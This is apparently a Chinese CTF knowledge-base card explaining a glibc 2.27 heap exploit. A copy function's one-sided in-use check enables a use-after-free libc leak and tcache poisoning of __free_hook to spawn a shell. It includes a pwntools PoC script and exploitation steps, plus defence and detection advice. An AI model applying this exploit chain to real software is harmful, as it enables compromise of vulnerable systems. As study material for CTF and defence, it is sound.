---
id: binary-pwn-heap-copy-paste-single-side-inuse-uaf-tcache-poison-freehook
title: 复制功能仅校验单侧在用：UAF 读取泄露 libc + 向已释放 tcache chunk 写 fd 毒化 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: copy-single-side-inuse-uaf-tcache-poison-freehook
tags:
- pwn
- heap
- glibc
- uaf
- tcache
- tcache-poisoning
- free-hook
- ctf
- glibc-2.27
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1071
  verified_at: '2026-12-11T17:49:34+08:00'
  notes: 已对照原文全文核对（原文无图片）：delete 仅 free(ptr) 不清指针；copy 校验为 isUsed[src]||isUsed[dst] 单侧在用；10x0x88 释放 1-8 后 8 进 unsortedbin、fd 偏移 0x3ebca0 泄露；0x70 块写 __free_hook 经 copy(1,7) 改写 tcache fd 后两次 malloc 劫持 __free_hook=system；非预期解作为变体记录。exp 未本机复跑，glibc 2.27 为题目环境故未设 affected_versions。
url: /docs/binary/pwn/heap/binary-pwn-heap-copy-paste-single-side-inuse-uaf-tcache-poison-freehook/
draft: false
kb_aliases:
- copy/paste 功能 UAF
- 单侧在用校验绕过
- 已释放 chunk 作为拷贝源泄露 libc
- 向 tcache 空闲 chunk 写 fd 毒化
- tcache 链表劫持 __free_hook
---

## 一句话结论

程序提供 create/delete/view/copy 四个日记功能，delete 只 free 数据指针而不清空指针与结构体，copy 的“源/目的都需在用”校验被写成 `isUsed[src] || isUsed[dst]`（单侧在用即可）；于是可以把 unsortedbin 中已释放 chunk 的 fd/bk 拷贝到在用 chunk 里泄露 libc，再把 `__free_hook` 地址拷贝进 tcache 空闲 0x90 chunk 的用户数据（即其 fd 字段），完成 tcache 链表毒化，最终把 `__free_hook` 改写为 `system` 并 free 一个存有 `/bin/sh` 的 chunk 拿 shell（glibc 2.27 环境）。

## 原理

- 对象布局：全局数组 `Chunks[10]` 保存结构体 `{ptr, size, isUsed, day}` 指针；create 先 `malloc(0x18)` 申请结构体，再按用户输入的大小 `malloc(size)` 申请数据区并读入内容。
- delete 的缺陷：仅把 `isUsed=0` 并 `free(Chunks[i]->ptr)`，既不清空 `ptr` 也不释放结构体。结构体因此一直存在且字段可读，`ptr` 仍指向已释放 chunk——这是 UAF 的根。
- copy 的缺陷：`Chunks[src] && Chunks[dst] && (isUsed[src] || isUsed[dst])` 用的是逻辑或。只要任意一侧“在用”，`memcpy(dst->ptr, src->ptr, src->size)` 就会执行。于是已释放的索引既可作为**拷贝源**（读到已释放 chunk 内的元数据），又可作为**拷贝目的**（向已释放 chunk 的用户数据写任意内容）。
- 泄露原理：释放 8 块 0x90 chunk 后，tcache 装满 7 块，第 8 块进入 unsortedbin，其 fd/bk 指向 `main_arena+96`。`copy(已释放索引8, 在用索引0)` 把这块内存拷进 chunk0，`show(0)` 即输出 libc 地址。
- 毒化原理：glibc 2.27 的 tcache 空闲 chunk 把 next 指针存放在用户数据偏移 0 处（无 key、无 safe-linking）。把 `__free_hook` 地址作为数据 `copy` 进一个已释放的 0x90 tcache chunk，就等于改写该 chunk 的 fd；之后两次 `malloc(0x90)` 依次弹出该 chunk 与 `__free_hook`，第二次分配返回 `__free_hook`，写入 `system` 即完成劫持。
- 收尾原理：把 `/bin/sh` 写进一块普通 chunk，free 时 `__free_hook(ptr)` 被调用，等价于 `system("/bin/sh")`。
- 漏洞根因是“生命周期校验只要求单侧成立”——对象的释放状态与拷贝接口的可达性没有一致约束；delete 不清指针使已释放对象仍可参与操作。

## 触发条件

- glibc 2.27 一类无 tcache key/safe-linking 的版本（示例 Ubuntu GLIBC 2.27-3ubuntu1.4，存在 `__free_hook`）；
- 程序存在“按索引拷贝”接口，且仅校验源/目的之一在用（或等价地允许对已释放对象做读写）；
- delete 后结构体与数据指针保留，已释放索引仍可被 copy/view 引用；
- 索引数量与分配大小可控，能布置 tcache 与 unsortedbin；
- 已知 libc 版本对应偏移（示例 unsortedbin fd 偏移 0x3ebca0）。

## 利用步骤

1. 申请 10 块大小 0x88（对应 0x90 chunk），释放索引 1~7 填满 tcache，再释放索引 8 使其进入 unsortedbin。
2. `copy(8, 0)` 把已释放 chunk8 的内容（fd = `main_arena+96`）拷入在用的 chunk0；`show(0)` 读出 8 字节，减去 0x3ebca0 得 libc 基址。
3. 申请一块 0x70 大小的 chunk（索引 1，不同 size class，避免扰动 0x90 tcache），内容写 `p64(__free_hook)`。
4. `copy(1, 7)`：索引 7 是已释放的 0x90 tcache chunk，把 `__free_hook` 写入其用户数据，即改写其 fd——链表变为 `7 -> __free_hook -> 0`。
5. `add(2, 0x88, "/bin/sh\x00")` 弹出 chunk7；`add(3, 0x80, p64(system))` 弹出 `__free_hook` 并把 `system` 写入。
6. `remove(2)` 释放存放 `/bin/sh` 的 chunk，触发 `__free_hook` → `system("/bin/sh")`。

## PoC

```python
# 关键片段（pwntools/pwncli；索引、偏移按目标调整）
for i in range(10):
    add(i, 0x88, b"")
for i in range(1, 9):
    remove(i)                 # 1-7 进 tcache，8 进 unsortedbin

copy(8, 0)                    # UAF 读：把 unsortedbin chunk 的 fd 拷进在用 chunk
show(0)
leak = u64(io.recv(8).ljust(8, b"\x00"))
libc.address = leak - 0x3ebca0

add(1, 0x70, p64(libc.sym["__free_hook"]))   # 任意数据块装目标地址
copy(1, 7)                    # 写已释放 tcache chunk 的 fd = __free_hook

add(2, 0x88, b"/bin/sh\x00")  # 弹出 tcache 头 chunk7
add(3, 0x80, p64(libc.sym["system"]))  # 返回 __free_hook，写 system
remove(2)                     # __free_hook("/bin/sh") -> system("/bin/sh")
```

## 变体与关联

- 同一缺陷的另一条链：不直接写 tcache fd，而是先借堆重叠篡改某日记结构体的 `ptr` 指向 `__free_hook`，再用 copy 把 `system` “拷贝”到该地址（文章作者给出的非预期解，思路同为把 copy 变成任意地址写）。
- 泄露段是通用模式：tcache 填满后多释放的 chunk 进入 unsortedbin，读回 fd/bk 泄露 libc；参见 [[binary-pwn-heap-uaf-unsorted-bin-libc-leak]]。
- 毒化段与“fastbin stash 进 tcache 后改 fd”类题目同源，区别在于本卡直接用应用层 copy 写空闲 chunk 的用户数据；参见 [[binary-pwn-heap-glibc231-fastbin-stash-tcache-freehook-system]]。
- 若目标为 glibc 2.32+，fd 需按 safe-linking 编码（`target ^ (chunk_addr >> 12)`）；2.34+ 无 `__free_hook`，需改用 `exit_funcs`/IO 链等收尾。

## 检测与防御

- 防御：delete 后立即置空 `ptr` 并从容器移除；copy/create 校验全部操作对象处于“在用”状态（AND 而非 OR）；tcache 开启 key（glibc 2.29+）与 safe-linking（2.32+）；新版本 glibc 移除 hook。
- 检测：同一索引在 delete 后仍被 copy/view 引用的异常序列；tcache fd 指向 libc 地址；对 `main_arena` 附近地址的读取；`__free_hook` 被写入非 libc 自有值。
